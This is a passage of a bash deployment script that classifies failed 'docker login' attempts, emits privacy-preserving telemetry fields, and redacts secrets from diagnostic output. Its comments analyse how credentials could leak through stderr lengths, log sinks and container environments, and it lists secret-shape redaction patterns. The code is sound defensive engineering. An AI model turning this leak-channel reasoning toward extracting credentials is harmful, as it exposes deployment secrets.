  case "${1:-}" in *'error saving credentials'*)  printf 'errsaving,' ;; esac        # cred-store family
  case "${1:-}" in *'error storing credentials'*) printf 'errstoring,' ;; esac       # cred-store family
  case "${1:-}" in *'error getting credentials'*) printf 'errgetting,' ;; esac       # cred-store family
  # --- INFERRED (#6565): the errno itself. `kw=errsaving` fired ALONE on both registries, so the
  # errno matches NONE of the arms above — H-D, the case the hatch exists for. These six name it.
  # Strings are Go's `syscall.Errno.Error()` renderings, measured byte-exact; Go renders lowercase
  # (C `strerror` capitalizes — do not "fix" the case). Lengths, also measured: enomem 22,
  # eperm 23, erofs 21, eio 18, einval 16, enoent 25.
  # HONEST LIMIT, stated because six looks more principled than it is: the round's arithmetic
  # admits ONLY a 22-char errno, so only `enomem` can fire IF that arithmetic holds. The other
  # five are reachable only if it does NOT — and then six guesses cover ~5% of ~130 errnos. Six is
  # CHEAP, not principled. `errno_chars` (in `_login_hatch`) is what actually bounds the set.
  case "${1:-}" in *'cannot allocate memory'*)    printf 'enomem,' ;; esac           # ENOMEM (22)
  case "${1:-}" in *'read-only file system'*)     printf 'erofs,' ;; esac            # EROFS  (21)
  case "${1:-}" in *'no such file or directory'*) printf 'enoent,' ;; esac           # ENOENT (25)
  case "${1:-}" in *'invalid argument'*)          printf 'einval,' ;; esac           # EINVAL (16)
  case "${1:-}" in *'input/output error'*)        printf 'eio,' ;; esac              # EIO    (18)
  case "${1:-}" in *'operation not permitted'*)   printf 'eperm,' ;; esac            # EPERM  (23)
  # --- FALSIFIED by measurement; free here, would have been harmful as arms ---
  case "${1:-}" in *'non-TTY device'*) printf 'nontty,' ;; esac
  case "${1:-}" in *'Cannot connect to the Docker daemon'*) printf 'daemonconn,' ;; esac
  case "${1:-}" in *'credential helper'*) printf 'credhelperphrase,' ;; esac
}

# _login_tok <first-token> (#6497): EMITTER. The first token's PATTERN CLASS. Never the raw word.
#
# The arms are PATTERNS, not literals, and that is load-bearing. Measured against the originally
# proposed exact-match allow-list, 3 of 8 entries were provably DEAD — `error:` (non-TTY, note
# the trailing colon), `time="2026-07-16T…"` (daemon-down), `WARNING!` — including the two best
# H-D candidates. The first engineer seeing `tok=other` on every real failure loosens the match;
# under Form A, loosening `^time$` -> `time*` makes the emitted value the raw timestamp — a live
# unbounded input echo shipped to a third party, with the leak canary STILL GREEN because a
# timestamp is not the synthetic credential the fixture planted. Under Form B, loosening a
# pattern is free. That is what makes "an unmeasured token is cheap in the hatch" SAFE.
_login_tok() {
  case "${1:-}" in
    error*)        printf 'error' ;;        # measured: cred-store family AND non-TTY (`error:`)
    Error*)        printf 'Error' ;;        # measured: `Error response from daemon: …`
    time=*)        printf 'time' ;;         # measured: dockerd logrus shape
    WARNING*)      printf 'WARNING' ;;      # measured: the unencrypted-credentials notice
    Cannot*)       printf 'Cannot' ;;
    failed*)       printf 'failed' ;;
    denied*)       printf 'denied' ;;
    unauthorized*) printf 'unauthorized' ;;
    *)             printf 'other' ;;
  esac
}

# _login_hatch <stderr> <stdout_chars> <rc> (#6497): the escape hatch, for EVERY failed login.
#
# NOT `unclassified`-only. That mechanism defeats its own goal: both surviving cred-store
# hypotheses share the measured prefix `error saving credentials`, so once the `cred_store` arm
# lands BOTH classify as `cred_store`, an `unclassified`-only hatch never runs, and H-A and H-C
# become BYTE-IDENTICAL in the emit — `unclassified` reproduced under a new name, in the change
# whose entire purpose is to drain it. Firing on every failed login costs nothing (the fields are
# closed-vocabulary) and is also what makes a confidently-wrong arm VISIBLE in production
# telemetry: `class=transport kw=errsaving` is self-evidently wrong the moment it appears. That
# is the only reason the arms below are auditable at all.
#
# CALL IT AS: hatch="$( ( _login_hatch … ) || true )" — see _docker_login_capture's callers.
# The subshell is a MECHANISM, not a discipline: it is the ONLY construct measured to contain
# BOTH abort classes (`set -u` unbound AND `set -e` nonzero rc). `x="$(f)" || true` does NOT
# contain an unbound expansion — the parent dies. Trade accepted: a broken hatch goes dark
# instead of wedging prod, which is the contract the Observability block states (`fail_loud:
# false — a telemetry failure must never abort a deploy`).
#
# Fields, and why each is free of the no-echo constraint:
#   rc            — an integer from `$?`, numeric-guarded at the capture site. `125/126/127`
#                   (docker missing/not executable/not on PATH), `137` (OOM-killed mid-login) and
#                   `124` (timeout wrapper) are each actionable from this field ALONE.
#   stderr_chars  — `${#e}`. A non-injective function of the stderr whose value is INVARIANT
#                   under substitution of any fixed-length secret. It discloses shape, never
#                   content. Safe because each pull token is fixed-length FOR ITS FORMAT — zot:
#                   `zot-registry.tf` › `random_password.zot_pull` (`length = 40`); GHCR: a PAT,
#                   whose length is fixed by its format — so a registry echoing the token moves
#                   this by the SAME amount for EVERY possible token value of that format; the
#                   channel carries zero bits about content, not "few bits". (Do NOT restate "40"
#                   for GHCR: the repo disagrees with itself on which PAT format is live —
#                   `variables.tf` says fine-grained (`github_pat_…`, 93 chars), a sibling spec
#                   records a classic `ghp_…` (40). The security property holds under EITHER,
#                   because it turns on FIXED-ness, not on the number. Asserting an unverified
#                   40 here would be exactly the false-measured-comment this change exists to
#                   drain.)
#                   Fixed length is necessary but NOT sufficient: it also needs an
#                   escape-invariant alphabet. `special = false` on the zot token gives
#                   `[A-Za-z0-9]{40}`, so no character expands under a registry's JSON/URL
#                   escaping; a token containing `"` or `\` would move this length by a
#                   CONTENT-DEPENDENT amount under a JSON-escaping registry.
#                   *** TRIGGER — IF EITHER TOKEN (a) BECOMES VARIABLE-LENGTH (a JWT, an
#                   OIDC-minted session token), (b) LEAVES THE ESCAPE-INVARIANT ALPHABET
#                   `[A-Za-z0-9_]` — note the underscore: BOTH GHCR PAT formats carry one
#                   (`ghp_…`, `github_pat_…`), so a bare `[A-Za-z0-9]` here reads as ALREADY
#                   FIRED against a live credential and would teach the next engineer to bucket
#                   needlessly or, worse, to ignore this trigger. `_` is escape-invariant, so the
#                   property above holds; the ALPHABET is the test, escape-invariance is the
#                   REASON (#6565) — or (c) IS
#                   ROTATED TO A LENGTH OTHER THAN ITS CURRENT ONE, THIS BECOMES A LENGTH ORACLE
#                   AND **BOTH `stderr_chars` AND `errno_chars` MUST BE BUCKETED** — the two fields
#                   are governed by this ONE paragraph and must be bucketed TOGETHER, in the same
#                   PR (`0 | 1-99 | 100-399 | 400+`). Bucketing only this field leaves
#                   `errno_chars` shipping `len(<credential>)` from the NARROWER final-colon
#                   segment, which is the same oracle through a smaller window — #6565 added that
#                   field under this paragraph's governance, so the plural is load-bearing, not
#                   stylistic. *** (c) is the LIKELIEST
#                   and was missing: `ZOT_PULL_TOKEN` is an htpasswd credential whose length is a
#                   Doppler value, not a format invariant — a rotation to a different length is
#                   an ordinary operator action that (a) does not describe. The zot side is
#                   pinned by `random_password.zot_pull` (`length = 40`), so (c) fires only if
#                   that resource changes; the reverse-citation there says so. *** Bucketing now
#                   would destroy the empty-vs-unmatched split for a risk that does not yet
#                   exist — but the trigger is written down here so it is not re-derived from
#                   scratch. NOTE the trigger's firing condition is ALREADY SCHEDULED:
#                   `specs/feat-registry-oidc-migration/spec.md` FR2/FR3 replace both tokens with
#                   control-plane-signed zot JWTs. Reverse-citations are planted at
#                   `random_password.zot_pull` and in that spec's touch-point list so the engineer
#                   executing it reaches this paragraph.
#                   The declared threat (`docker login` stderr can echo a USERNAME) is not covered
#                   by the length argument above, which clears only the token: `stderr_chars`
#                   does move by `len(username)`. Accepted, not overlooked — `ZOT_PULL_USER` is a
#                   declared non-secret constant and the GHCR username is public as the package
#                   owner, so it discloses a per-host constant that is already public.
#   stdout_chars  — `${#o}`, computed inside _docker_login_capture. The stdout TEXT never leaves
#                   that function's inner subshell; only its length does. Decides H-B, which is a
#                   DISJUNCTION ("the text went to stdout, which is discarded, OR nowhere at
#                   all") that `stderr_chars=0` merely RESTATES rather than decides:
#                     stderr_chars>0                 -> matched no arm; the remedy is an arm
#                     stderr_chars=0 stdout_chars>0  -> H-B-stdout; the remedy is stream capture
#                     stderr_chars=0 stdout_chars=0  -> H-B-nowhere / H-D; and `rc` names it
#                   That splits H-B in ONE event. Shipping stderr_chars alone and inferring
#                   "len=0 => capture stdout" is an inference, not a measurement.
#   errno_chars   — `${#suffix}` where suffix is the text after the LAST ": " (#6565). The field
#                   that ENDS the guessing rather than extending it.
#                   WHY IT EXISTS: `kw` answers "is it one of these N literals?" — six probes is
#                   ~5% coverage of ~130 errnos if the round's 22-char arithmetic is wrong (and
#                   that arithmetic rests on the verb being `open()` and the path being 32 chars,
#                   BOTH read from code, NEITHER observed). This field bounds ALL ~130 in ONE
#                   round AND tests that premise instead of assuming it.
#                   MEASURED PROPERTY, and the reason it beats `stderr_chars` here: it is
#                   INVARIANT under docker's uint32 temp suffix. The live datum was
#                   `stderr_chars=96` (zot) and `97` (ghcr), and it took arithmetic to conclude
#                   those were the IDENTICAL error differing only by a 9- vs 10-digit suffix.
#                   `errno_chars` reports 22 for BOTH. It skips the inference.
#                   NO-ECHO — RE-CONFIRMED, NOT INHERITED from `stderr_chars`. Inheriting would be
#                   unearned: this NARROWS the segment, and a narrower segment is a priori a
#                   sharper oracle, so the argument has to be re-run rather than assumed.
#                   It re-runs clean: this is a LENGTH, and the same fixed-length property that
#                   clears `stderr_chars` clears it — substituting any value of a FIXED-length
#                   token yields a CONSTANT length, so the channel carries zero bits about token
#                   content (the property turns on fixed-ness, not on any particular number, so it
#                   holds under either PAT format the repo disagrees about). If a username lands in
#                   the final colon segment this moves by `len(username)` — the SAME residual
#                   `stderr_chars` already carries and accepts, for the same reason (a declared
#                   non-secret constant / the public package owner). The narrowing creates no new
#                   channel. *** The `stderr_chars` TRIGGER above governs this field TOO: if either
#                   token becomes variable-length or leaves the escape-invariant `[A-Za-z0-9_]`,
#                   bucket BOTH. ***
#                   Degenerate input (no ": " anywhere) makes the segment the whole string, so
#                   `errno_chars == stderr_chars`. That is not a defect — it is how "there was no
#                   colon segment" reports itself, using a comparison the reader already has.
#   kw / tok      — closed vocabulary, by construction (see the emitters).
#   docker_ver    — /work Phase 0: `cloud-init.yml:428` installs `docker-ce` UNPINNED, web-1 has
#                   not been replaced since 2026-03-17, and its docker version is NOT OBSERVABLE
#                   in any telemetry — so the plan's "re-measure on the pinned host version"
#                   could not be done and every arm here cites a 29.4.3 measurement instead.
#                   Rather than guess or ask the operator, the instrument makes the host
#                   self-report (hr-no-dashboard-eyeball-pull-data-yourself). It is our OWN
#                   binary's version string matched by a fixed numeric regex, so it cannot echo
#                   input. Empty (docker absent — see rc=127) renders `unknown`.
#
# NOTE the measured asymmetry: on SUCCESS stderr is NON-empty (the 192-char
# `WARNING! Your credentials are stored unencrypted…` notice) and stdout carries
# `Login Succeeded`. Irrelevant here — we classify only on failure — but it forbids any future
# "stderr empty => success" shortcut.
_login_hatch() {
  # $2 defaults to EMPTY, never to a numeric literal. The #5145 client/server budget-drift guard
  # greps the WHOLE script (not comment-aware, not function-scoped) for a second positional
  # defaulted to digits, and requires exactly ONE match — the `local interval=` in
  # `ci-deploy.sh` › `verify_inngest_health()`. Defaulting this one to a number silently turns
  # that unrelated guard RED. The numeric guard below renders a missing value as `parse_error`,
  # which is more honest than a defaulted 0 anyway.
  # (Do not restate the offending pattern literally in this comment: the guard would match it.)
  local _e="${1:-}" _oc="${2:-}" _rc="${3:-}"
  local _kw _tok _first _dver _errseg
  _kw="$(_login_kw "$_e")"
  # First whitespace-delimited token, via expansion — no subprocess, no split of the rest.
  _first="${_e%%[[:space:]]*}"
  _tok="$(_login_tok "$_first")"
  # #6565: the final ": "-delimited segment — where an errno renders in a Go `os.PathError`
  # ("<op> <path>: <errno>"). Expansion only: no subprocess, and the TEXT never leaves this
  # function — only `${#_errseg}` is printed. No ": " present => the whole string, so
  # errno_chars == stderr_chars (see the field's note above).
  _errseg="${_e##*: }"
  # Bounded + no-echo-safe: our own binary, matched by a fixed numeric regex. The subshell +
  # `|| true` keeps a missing/failing docker from aborting anything.
  _dver="$( ( docker --version 2>/dev/null | grep -oE '[0-9]+\.[0-9]+\.[0-9]+' | head -1 ) || true )"
  case "$_rc" in ''|*[!0-9]*) _rc='parse_error' ;; esac
  case "$_oc" in ''|*[!0-9]*) _oc='parse_error' ;; esac
  printf 'rc=%s stderr_chars=%s errno_chars=%s stdout_chars=%s kw=%s tok=%s docker_ver=%s' \
    "$_rc" "${#_e}" "${#_errseg}" "$_oc" "${_kw%,}" "${_tok:-other}" "${_dver:-unknown}"
}

# _docker_login_capture <registry> <user> <token> (#6497): run `docker login` and capture the
# stderr TEXT, the stdout LENGTH, and the rc — with NO TEMP FILE, in ONE invocation.
# Returns 0 iff the login succeeded, so callers keep the `if …; then` shape they already had
# (an `if` condition is exempt from `set -e`).
# Sets: LOGIN_ERR (stderr text) · LOGIN_OUT_CHARS (stdout LENGTH — the text never escapes) ·
#       LOGIN_RC (numeric-guarded).
#
# WHY NO `mktemp` — this is not a style preference. The file has two divergent idioms and the
# unsafe one (`perr="$(mktemp 2>/dev/null || echo /tmp/ci-deploy-pull.err)"`, in
# `ci-deploy.sh` › `pull_image_with_fallback()`) degrades to
# a WORLD-READABLE FIXED PATH holding registry stderr that may echo the credential. And a bare
# `mktemp` is itself an abort vector under `set -e` when /tmp is full — which IS hypothesis H-C.
# A mktemp-based instrument would WEDGE PROD on the first deploy after merge, in exactly the
# scenario it exists to diagnose. Variable capture is strictly better on every axis: no
# filesystem, no mode question, no `rm -f`, no cleanup-on-abort gap, no /tmp-full abort; the
# secret-adjacent text never leaves process memory. It also makes `${#LOGIN_ERR}` the true length
# by construction, so there is no `tail -c 400` truncation edge to reason about.
#
# THE TOKEN never reaches argv: it is a bash function POSITIONAL (shell memory, not a process
# argument list — `ps` / /proc/<pid>/cmdline show only `docker login <reg> -u <user>
# --password-stdin`), and it reaches docker through the `printf` BUILTIN piped to
# --password-stdin. Unchanged from the three call sites this replaces.
#
# Sharp edges, all of which this file has already been bitten by once:
#   1. `local _rec` and the assignment are SEPARATE statements. `local x="$(cmd)"` makes `local`
#      the exit status and SWALLOWS the rc (the file already knows this — see the
#      `local prelude_stage` / `prelude_stage="$(…)"` split that stood in this file's GHCR
#      prelude until #8036 1c deleted it).
#   2. `2>&3 3>&-` order, and `1>&3`-style ordering generally: the stream you dup FIRST is
#      resolved against the fd table as it stands at that moment.
#   3. `$(…)` strips trailing newlines, so `stdout_chars` (`${#_o}`, measured after the inner
#      `$( )`) excludes stdout's trailing newline, while the stderr sits MID-record (followed by
#      `\036…`) so its trailing newline survives into `LOGIN_ERR` and IS counted. A docker
#      writing exactly "\n" to each stream renders `stderr_chars=1 stdout_chars=0`. Immaterial to
#      the H-B split (which turns on 0 vs >0 for real shapes) but the two fields are not
#      symmetric and T-5B-11 pins `stderr_chars` as the TRUE length.
#   4. `${#…}` counts CHARACTERS under a UTF-8 locale and BYTES under C/POSIX. This script sets
#      no LANG/LC_ALL and runs as an SSH FORCED COMMAND, where sshd exports no locale and no
#      AcceptEnv is configured — so on the deploy path this is almost certainly counting BYTES,
#      and the field name `stderr_chars` is imprecise. Named and left alone deliberately:
#      `export LC_ALL=…` would change collation and matching for the WHOLE script (every `sort`,
#      every `grep` range) to fix a field name, which is a far larger behavioural change to every
#      web host than the instrument it would be serving. The security argument is unaffected
#      either way — the tokens are `[A-Za-z0-9]`, where bytes == chars — and so is the H-B split.
#      Recorded rather than asserted away: this comment previously claimed the UTF-8 reading as
#      fact, which was the very thing it warned against one clause later.
#
# The record is `<stderr><RS><rc><RS><stdout_chars>`, parsed from the END with `##`/`%`, so an
# RS occurring inside the stderr cannot corrupt the rc or the length.
#
# UNBOUNDED READ — accepted, named rather than left implicit. `LOGIN_ERR` accumulates the whole
# stderr in shell memory with no cap; `>/dev/null 2>&1` bounded it at zero, and `tail -c 400` was
# deliberately designed out to get a TRUE length (AC5), which is what removes the bound. Measured:
# a 5 MB stderr yields `stderr_chars=5000000` with no deadlock and the parent surviving — the pipe
# IS read concurrently, so there is no fd deadlock here; the residue is purely RSS. Accepted
# because both peers are trusted and reachable only from this host: zot is on the private net
# (10.0.1.30, deny-all), GHCR is TLS-pinned. A registry streaming unbounded stderr is a
# compromised-peer scenario in which an OOM-killed deploy is not the interesting loss.
_docker_login_capture() {
  local _reg="${1:-}" _user="${2:-}" _tok="${3:-}"
  local _rec _rc=0 _r1 _o=""
  LOGIN_RC=""; LOGIN_ERR=""; LOGIN_OUT_CHARS=0
  # stdout -> the INNER $( ) -> $_o, which dies with this subshell (only ${#_o} escapes).
  # stderr -> fd3 -> the OUTER $( ) -> the head of the record.
  _rec="$( { _o="$(printf '%s' "$_tok" | docker login "$_reg" -u "$_user" --password-stdin 2>&3 3>&-)" || _rc=$?; printf '\036%s\036%s' "$_rc" "${#_o}"; } 3>&1 )"
  LOGIN_OUT_CHARS="${_rec##*$'\036'}"
  _r1="${_rec%$'\036'*}"
  LOGIN_RC="${_r1##*$'\036'}"
  LOGIN_ERR="${_r1%$'\036'*}"
  # Numeric guard: defence in depth. The end-anchored parse above already yields the true rc
  # even when the stderr contains an RS, but this makes "rc can never echo input" STRUCTURAL
  # rather than argued — the same standard the emitter is held to.
  case "$LOGIN_RC" in ''|*[!0-9]*) LOGIN_RC='parse_error' ;; esac
  case "$LOGIN_OUT_CHARS" in ''|*[!0-9]*) LOGIN_OUT_CHARS='parse_error' ;; esac
  [[ "$LOGIN_RC" == "0" ]]
}

# _docker_login_failure_class <stderr-content> (#6497): classify a FAILED `docker login` into a
# fixed enum. Registry-NEUTRAL (was `_zot_login_failure_class`): the GHCR sites reuse it rather
# than forking a second classifier, because two classifiers drift. Takes the stderr CONTENT as
# $1, never a path (the precedent's security/P2-E trap).
#
# NOT _pull_result_is_auth_denied (:530). That predicate greps 'unauthorized|denied|forbidden'
# as ONE bucket — correct for its job (is this an auth problem at all?), wrong for this one,
# which must say WHICH failure so the operator knows which subsystem to fix.
#
# --- registry-neutral preamble (both are dockerd behaviours, not registry behaviours) --------
# `docker login` issues exactly ONE request: GET /v2/. `authz_denied` matches ONLY a literal
# `403`; bare 'denied'/'forbidden' are deliberately NOT matched, because `connect: permission
# denied` is a SOCKET error and an early bare-'denied' arm would steal it from `transport` and
# send the operator hunting an authz bug that does not exist.
#
# --- Per-registry measured behaviour ---------------------------------------------------------
# zot, with this repo's exact accessControl. The version, the date and the re-measurement status of
# the claim below live in zot-image.provenance.md, '## Version-scoped claim register' (row 1), not
# here: this file feeds triggers_replace, so a version or date in it would make every zot bump edit it.
# The measurement (#9252) was made by running the pinned image locally against this config:
#   GET /v2/ answers 200 or 401 — NEVER 403. A user with ZERO accessControl policies still gets
#   `Login Succeeded` (200); zot enforces authz at the MANIFEST endpoint (/v2/<repo>/manifests/
#   <tag> -> 403), which the login path never touches. Consequences, both zot-scoped:
#     1. `authz_denied` is effectively unreachable AGAINST ZOT, and is kept purely as a
#        defensive tripwire there — a 403 must never be silently read as an authn failure.
#     2. A BROKEN zot accessControl is NOT observable here at all: login SUCCEEDS, ZOT_ACTIVE=1,
#        and the failure surfaces later at pull time. The login probe is the wrong layer for it;
#        `web-zot-consumer-probe.sh` is the layer meant to see it: a 403 on its `tags/list` read
#        with the pull credential lands in its unexpected-code arm (`SUPPRESS ping`). Only the
#        manifest-read 403 is measured (zot-image.provenance.md, claim register row 1); the
#        `tags/list` 403 is not.
# ghcr.io: UNMEASURED. Do NOT inherit zot's finding — GHCR can and does answer 403 (SAML/SSO
#   enforcement, org package policy, IP allow-lists), so for GHCR `authz_denied` is a LIVE arm,
#   not a tripwire, and consequence 2 above has no GHCR meaning. This paragraph says `unmeasured`
#   rather than guessing, which is the whole discipline: the previous version of this comment
#   asserted zot's "NEVER 403 / unreachable / purely a defensive tripwire" as a property of the
#   CLASSIFIER, and the registry-neutral rename alone made it a false statement about a live arm.
#
# --- ORDERING IS LOAD-BEARING. It was NOT before, and the comment that said so is now false. ---
# The previous text — "the arms are disjoint on real input" — was FALSIFIED by measurement: the
# arms genuinely overlap on real strings, and two shapes were landing CONFIDENTLY WRONG:
#   `error saving credentials: open <path>: permission denied`  -> `transport`  (transport's bare
#      `permission denied` steals a cred-store error and routes the operator to the network)
#   `received unexpected HTTP status: 504 Gateway Timeout`      -> `transport`  (transport's bare
#      `timeout`, matched case-insensitively, outranks the 5xx; 502/503 were unaffected — only
#      the timeout-worded 5xx bite)
# Precedence resolves both, and "ordering is load-bearing" is a red flag rather than a defense
# UNLESS it is pinned. It is, twice over: (i) BOTH precedence relations below are pinned by
# `ci-deploy.test.sh` › T-5B-12, whose two cases are fed MEASURED strings — and pinned in the only
# way that counts: the AC9 battery RELOCATED each arm after `transport` and watched the matching
# case go RED — cred_store's relocation reddened the cred-store EACCES case, server_error's
# reddened the 504 case, and each took down ONLY its own case. A reorder cannot mis-route
# silently. (No pass/total fractions here on purpose: a bare count rots on every test addition —
# these were written as `161/164` and were stale within the hour, which is the same lesson as a
# line number.) (ii) The hatch rides EVERY failed login, so a confidently-wrong arm is visible in
# production telemetry rather than discoverable only from the suite.
# (This citation named T-5B-11/T-5B-12 when written — test IDs PREDICTED before the tests existed,
# and both were wrong: T-5B-11 is the stderr_chars-true-length case. Corrected against the file.
# A comment naming the test that supposedly pins it, itself unpinned, is the exact defect class
# this change exists to drain — `cq-cite-content-anchor-not-line-number` is the same lesson for
# coordinates.)
# authn stays FIRST: the distribution/GHCR shape `denied: authentication required` renders a 401
# with the word 'denied' in it, and a 401 must land in `authn_rejected` even if a future arm
# reintroduces a bare 'denied'.
# `cred_store` precedes `server_error` so that a random mktemp-style path suffix in a cred-store
# error can never be scraped as a 5xx.
# `transport` is the arm that fires most on THIS fleet — private-NIC convergence (#6415) yields
# `network is unreachable`; zot OOM/restart (tracked as zot_oom_kills) yields `connection reset
# by peer` / `EOF` mid-connection. Leaving those in `unclassified` would recreate the
# undifferentiated bucket #6497 exists to drain.
#
# NOT ADDED, because measurement falsified them (/work Phase 0 + plan Research Reconciliation):
# `not a TTY` (the real string is `error: cannot perform an interactive login from a non-TTY
# device` — lowercase, hyphenated); `credential helper` (the phrase never appears); `Cannot
# connect to the Docker daemon` (unreproduced on the login path — `docker login` never contacts
# the daemon socket, so a `cli_daemon` arm was retired before it shipped). All three live in
# `_login_kw`, where being wrong is free.
_docker_login_failure_class() {
  local e="${1:-}"
  if printf '%s' "$e" | grep -ciE '\b401\b|unauthorized|authentication required|incorrect username or password' >/dev/null; then
    printf 'authn_rejected'
  elif printf '%s' "$e" | grep -ciE '\b403\b' >/dev/null; then
    printf 'authz_denied'
  elif printf '%s' "$e" | grep -ciE 'server gave HTTP response to HTTPS client|x509:|tls: failed to verify' >/dev/null; then
    printf 'tls_mismatch'
  elif printf '%s' "$e" | grep -ciE 'error saving credentials|error storing credentials|error getting credentials' >/dev/null; then
    printf 'cred_store'
  elif printf '%s' "$e" | grep -ciE '\b5[0-9]{2}\b' >/dev/null; then
    printf 'server_error'
  elif printf '%s' "$e" | grep -ciE 'connection refused|no route to host|network is unreachable|connection reset|broken pipe|: EOF|no such host|temporary failure in name resolution|context deadline exceeded|i/o timeout|timed out|timeout|permission denied' >/dev/null; then
    printf 'transport'
  else
    printf 'unclassified'
  fi
}

# _docker_login_http_status <stderr-content> (#6497): scrape the HTTP status dockerd echoes on a
# login rejection ("failed with status: 401 Unauthorized"). Registry-neutral (was
# `_zot_login_http_status`). The `status:` anchor is what keeps a host:port (`10.0.1.30:5000`,
# `dial tcp 127.0.0.1:15999`) from being scraped as a code — verified. Empty means ONLY "no
# status was rendered in this stderr"; it does NOT imply a transport failure — dockerd also
# renders a bare `unauthorized: authentication required` with no status: prefix, which is a real
# 401 with an empty tag here. `login_class` is the authoritative field; `login_http` is
# corroboration when present. Matches 5xx too, so a server_error carries its code.
_docker_login_http_status() {
  printf '%s' "${1:-}" | grep -oE 'status:[[:space:]]*[45][0-9]{2}' | grep -oE '[45][0-9]{2}' | head -1 || true
}

# _cred_err_tail <raw-stderr> (#7095): render a `doppler secrets get` stderr into something that
# is SAFE to put on a sink which leaves the box. journald tag `ci-deploy` is allowlisted by
# vector.toml and shipped to Better Stack UNSCRUBBED, so this is a credential boundary exactly
# like the Sentry POST that _docker_login_failure_class guards. Three bounds, and the order of
# the last two is load-bearing:
#   1. every control character and non-ASCII byte -> a single space. A raw CR/ESC on a log line
#      is both a terminal-injection vector and a record-splitter for the collector. `"` -> `'` so
#      the value can never terminate the err="…" field it is emitted into.
#   2. redact any `dp.st.`-prefixed substring. That is Doppler's own service-token prefix — i.e.
#      precisely what an "invalid token: dp.st.…" style error echoes straight back at us.
#   3. THEN bound to the last 200 bytes. REDACTION MUST PRECEDE TRUNCATION: truncating first can
#      cut the `dp.st.` prefix off the front of a token and leave an unredactable remainder as
#      the tail — the redactor would then have nothing left to match on.
# The TAIL and not the head, because a CLI error puts its cause at the end, not the front.
#
# #8016 reopened this helper's scope-lock. It now also sanitizes the blocking bwrap probe's
# captured output, and that caller changes the threat model: the canary is started with
# `--env-file`, which the daemon parses into Container.Config.Env and re-injects into the OCI
# process spec of EVERY subsequent `docker exec`. So the probe's exec target runs with the live
# prd secret set in its environment, and runc's populateProcessEnvironment can format an
# offending entry into stderr as `%q=%q`. The single dp.-anchored rule below was scoped to
# Doppler's own error text and does not cover that surface, hence the four added shape-anchored
# rules. Shape-anchored and not name-anchored on purpose: a name list is a claim about which
# vendors exist and is wrong the moment one is added.
#
# FAIL CLOSED. The pipeline runs under `set -o pipefail` inside the command substitution so a
# mid-pipeline tool death propagates. Without it, a `sed` that dies after the control-strip but
# before the redaction step lets the helper emit a PARTIALLY sanitized value and return 0 --
# i.e. it leaks precisely when its own machinery is broken.
# _cred_redact_env_values <VARNAME> -- substitute the LITERAL VALUES of the container's
# own env file out of a diagnostic string, in place.
#
# WHY THIS EXISTS AND WHY IT IS NOT OPTIONAL. The shape rules above are a PREFIX list, and
# a prefix list is the same claim as a name list -- "these are the vendors that exist" --
# just spelled differently. It is already wrong for this estate's most valuable secret:
# BYOK_ENCRYPTION_KEY is `openssl rand -hex 32`, i.e. 64 bare hex characters with no
# marker of any kind, and losing it makes every customer's stored BYOK credential
# permanently unrecoverable. ANTHROPIC_API_KEY (`sk-ant-…`, hyphens) misses rule 2 for the
# same reason. PEM bodies survive because runc's %q collapses a key to ONE printable line.
#
# A value-based arm needs no prediction: it substitutes what is actually in scope. Precedent
# is in this repo's own Art. 30 register at PA-8 (g) -- the #6982 git-data-emit bracket
# records "a value-based arm additionally substitutes the LUKS passphrase, WHICH NO PATTERN
# COULD MATCH". Same reasoning, same threat, different host.
#
# Bounded deliberately: values under 12 characters are skipped, because short values are
# things like `production` or `true` and substituting them would shred the diagnostic this
# whole change exists to produce. (Characters, not bytes -- but the `tr -c '[:print:]'`
# stage upstream runs under LC_ALL=C and blanks every non-ASCII byte, so only ASCII values
# can match at all and the two counts coincide.) Uses bash literal substitution
# (`${v//"$needle"/…}`), never a regex, so no metacharacter in a secret can alter the
# pattern; the replacement is quoted too, because under bash 5.2+ `patsub_replacement` an
# unquoted `&` in the key would expand to the matched value.
#
# LONGEST VALUE FIRST, and this ordering is load-bearing. Env-file order is arbitrary, and a
# SHORT public value that is a substring of a LONGER secret (a bare DB_HOST inside a
# DATABASE_URL of the shape scheme://user:password@host/db) substituted first rewrites the
# composite so the composite no longer matches -- the password then ships in clear, with a
# `<redacted:DB_HOST>` beside it certifying that redaction ran. Measured during #8026 review.
# Sorting by value length descending means every composite is consumed before any of its
# parts.
#
# Known limit, stated rather than implied: this runs AFTER the quote fold, so a value
# containing a literal `"` will not match. Secrets in this estate do not, and the shape
# rules remain as the backstop.
#
# ANCHORING, and why it is not `\b` and not bare. Measured both ways:
#   - `\b` is defeated by ANY preceding word character (`ZZZZsk_live_…` does not match,
#     because `Z`/`s` is word-to-word and yields no boundary);
#   - no anchor at all OVER-redacts catastrophically: a bare `ey[…]{4,}\.` ate
#     `libkeyring.so.1` -> `libkeyJ.REDACTED` and `/etc/keystore.p12.bak`, i.e. exactly the
#     missing-shared-object diagnostics (the 126/127 class) this change exists to surface.
# So: `(^|[^A-Za-z0-9])` for the prefix rules — stricter than `\b` (it admits `_` as a
# boundary, so `FOO_sk_live_…` matches) while refusing mid-word matches; and the JWT rule
# anchors on the literal `eyJ` with 8+ char segments, which is self-anchoring because `eyJ`
# is base64 for `{"` and does not occur inside ordinary words the way `ey` does.
#
# Residual, on the record: a shape-matching token glued directly to alphanumerics
# (`ZZZZsk_live_…`) still escapes the SHAPE rules. It does not escape the VALUE arm above
# whenever the secret is in the container's env file, which is the threat this reopening is
# actually about. `re_` (Resend) was deliberately DROPPED from the alternation: two chars is
# too broad (it ate `re_exec`, `re_try`), and RESEND_API_KEY is covered by value.
_cred_redact_env_values() {
  local -n _target="$1"
  [[ -n "${ENV_FILE:-}" && -r "${ENV_FILE:-}" ]] || return 0
  local _k _v _i _j _n=0 _best
  local -a _ks=() _vs=() _done=()
  # `|| [[ -n "$_k" ]]`: `read` returns non-zero on a final line with no trailing newline
  # while still filling the variables, and the last entry in the file is a secret like any
  # other.
  while IFS='=' read -r _k _v || [[ -n "$_k" ]]; do
    [[ -z "$_k" || "$_k" == \#* ]] && continue
    (( ${#_v} < 12 )) && continue
    _ks[_n]="$_k"; _vs[_n]="$_v"; _done[_n]=0; _n=$(( _n + 1 ))
  done < "$ENV_FILE"
  # Selection over the array rather than `sort`: no external tool on the redaction path, so
  # a missing binary cannot silently downgrade this arm to a no-op. n is the env-file line
  # count (tens), so the quadratic scan is nothing.
  for (( _i = 0; _i < _n; _i++ )); do
    _best=-1
    for (( _j = 0; _j < _n; _j++ )); do
      (( _done[_j] )) && continue
      if (( _best < 0 || ${#_vs[_j]} > ${#_vs[_best]} )); then _best=$_j; fi
    done
    _done[_best]=1
